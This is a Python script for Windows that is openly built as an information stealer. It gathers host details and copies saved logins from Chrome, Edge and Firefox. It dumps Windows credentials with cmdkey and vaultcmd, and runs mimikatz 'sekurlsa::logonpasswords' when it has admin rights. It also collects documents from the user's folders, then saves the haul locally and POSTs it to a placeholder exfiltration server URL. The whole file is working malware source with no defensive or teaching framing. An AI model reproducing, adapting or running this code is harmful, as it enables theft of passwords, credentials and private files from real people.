import os
import sys
import subprocess
import json
import shutil
import sqlite3
import glob
from datetime import datetime
import socket
import requests
import win32api
import win32file
import win32con
import ctypes

# --- CONFIGURATION ---
OUTPUT_DIR = os.path.join(os.path.dirname(sys.executable), "collected_data")
SERVER_URL = ""  # Set to http://[YOUR_SERVER]:[PORT]/exfil for remote exfil
EXFIL_LOCAL = True
LOG_FILE = os.path.join(OUTPUT_DIR, "log.txt")

# --- LOGGING ---
def log_message(msg):
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"[{datetime.now().isoformat()}] {msg}\n")
    print(f"[*] {msg}")

# --- USB DETECTION (Native API) ---
def detect_usb_insertion():
    drives = []
    for d in win32api.GetLogicalDriveStrings().split('\x00'):
        if d and d != 'C:\\':
            try:
                if win32file.GetDriveType(d) == win32con.DRIVE_REMOVABLE:
                    drives.append(d.strip('\\'))
            except:
                pass
    return drives

# --- SYSTEM INFORMATION ---
def collect_system_info():
    import platform
    import getpass
    info = {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "os": platform.system() + " " + platform.release(),
        "architecture": platform.machine(),
        "timestamp": datetime.now().isoformat(),
        "ip_address": socket.gethostbyname(socket.gethostname()),
        "cpu": platform.processor(),
        "usb_drives": detect_usb_insertion()
    }
    try:
        import netifaces
        info['interfaces'] = netifaces.interfaces()
    except:
        pass
    return info

# --- BROWSER CREDENTIAL HARVESTER ---
def harvest_browser_data():
    browser_data = {}
    user_dir = os.path.expanduser("~")

    # Chromium-based browsers (Chrome, Edge)
    chrome_paths = [
        os.path.join(user_dir, "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data"),
        os.path.join(user_dir, "AppData", "Local", "Microsoft", "Edge", "User Data", "Default", "Login Data")
    ]

    for path in chrome_paths:
        if os.path.exists(path):
            try:
                temp_path = os.path.join(os.environ['TEMP'], f"{os.path.basename(os.path.dirname(os.path.dirname(path)))}_login.db")
                shutil.copy2(path, temp_path)
                conn = sqlite3.connect(temp_path)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                rows = cursor.fetchall()
                conn.close()
                os.remove(temp_path)
                if rows:
                    browser = "chrome" if "Chrome" in path else "edge"
                    browser_data[browser] = [{"url": r[0], "username": r[1], "password": r[2][:50] if r[2] else ""} for r in rows[:10]]
            except Exception as e:
                log_message(f"Browser read error: {str(e)}")

    # Firefox
    firefox_profiles = glob.glob(os.path.join(user_dir, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles", "*.default-release"))
    for profile in firefox_profiles:
        logins_path = os.path.join(profile, "logins.json")
        if os.path.exists(logins_path):
            try:
                import json as json_ff
                with open(logins_path, "r", encoding="utf-8") as f:
                    data = json_ff.load(f)
                    if "logins" in data:
                        browser_data["firefox"] = [{"hostname": l["hostname"], "username": l["encryptedUsername"][:20]} for l in data["logins"][:10]]
            except Exception as e:
                log_message(f"Firefox read error: {str(e)}")

    return browser_data

# --- WINDOWS CREDENTIAL DUMPER ---
def dump_windows_creds():
    results = {}
    try:
        output = subprocess.run(["cmdkey", "/list"], capture_output=True, text=True, shell=True)
        results["cmdkey"] = output.stdout
    except Exception as e:
        results["cmdkey_error"] = str(e)

    try:
        output = subprocess.run(["vaultcmd", "/listcreds:"], capture_output=True, text=True, shell=True)
        results["vault"] = output.stdout
    except Exception as e:
        results["vault_error"] = str(e)

    mimikatz_path = os.path.join(os.path.dirname(sys.executable), "mimikatz.exe")
    if os.path.exists(mimikatz_path):
        try:
            if ctypes.windll.shell32.IsUserAnAdmin():
                commands = ["privilege::debug", "sekurlsa::logonpasswords", "exit"]
                cmd = " ".join(commands)
                result = subprocess.run([mimikatz_path, cmd], capture_output=True, text=True, timeout=30, shell=True)
                results["mimikatz"] = result.stdout[:2000]
            else:
                results["mimikatz"] = "Admin required"
        except Exception as e:
            results["mimikatz_error"] = str(e)

    return results

# --- FILE COLLECTOR ---
def collect_files():
    user_dir = os.path.expanduser("~")
    targets = [
        os.path.join(user_dir, "Documents"),
        os.path.join(user_dir, "Desktop"),
        os.path.join(user_dir, "Downloads"),
    ]
    extensions = ['.txt', '.doc', '.docx', '.xls', '.xlsx', '.pdf', '.zip', '.rar', '.7z', '.ps1', '.bat', '.cmd']
    collected = []

    for target in targets:
        if not os.path.exists(target):
            continue
        try:
            for root, _, files in os.walk(target):
                if root.count(os.sep) - target.count(os.sep) > 2:
                    continue
                for file in files:
                    if any(file.lower().endswith(ext) for ext in extensions):
                        file_path = os.path.join(root, file)
                        try:
                            if os.path.getsize(file_path) < 10 * 1024 * 1024:
                                collected.append(file_path)
                        except:
                            pass
        except Exception as e:
            log_message(f"Scan error {target}: {str(e)}")

    return collected[:20]

# --- EXFILTRATION ---
def exfiltrate(data):
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = os.path.join(OUTPUT_DIR, f"collected_{timestamp}.json")
    with open(filename, 'w', encoding='utf-8') as f:
        json.dump(data, f, indent=2, default=str)
    log_message(f"Data saved: {filename}")

    if SERVER_URL:
        try:
            response = requests.post(SERVER_URL, json=data, timeout=10)
            log_message(f"Remote exfil: {response.status_code}" if response.status_code == 200 else f"Remote exfil failed: {response.status_code}")
        except Exception as e:
            log_message(f"Remote exfil error: {str(e)}")

    return filename

# --- MAIN ---
def harvest():
    log_message("Harvest started")
    collected = {
        "system_info": collect_system_info(),
        "browser_creds": harvest_browser_data(),
        "windows_creds": dump_windows_creds(),
        "files_collected": collect_files(),
    }
    exfiltrate(collected)
    log_message("Harvest complete")

    if not sys.executable.endswith(".exe") or not hasattr(sys, 'frozen'):
        input("\nPress Enter to exit...")

if __name__ == "__main__":
    harvest()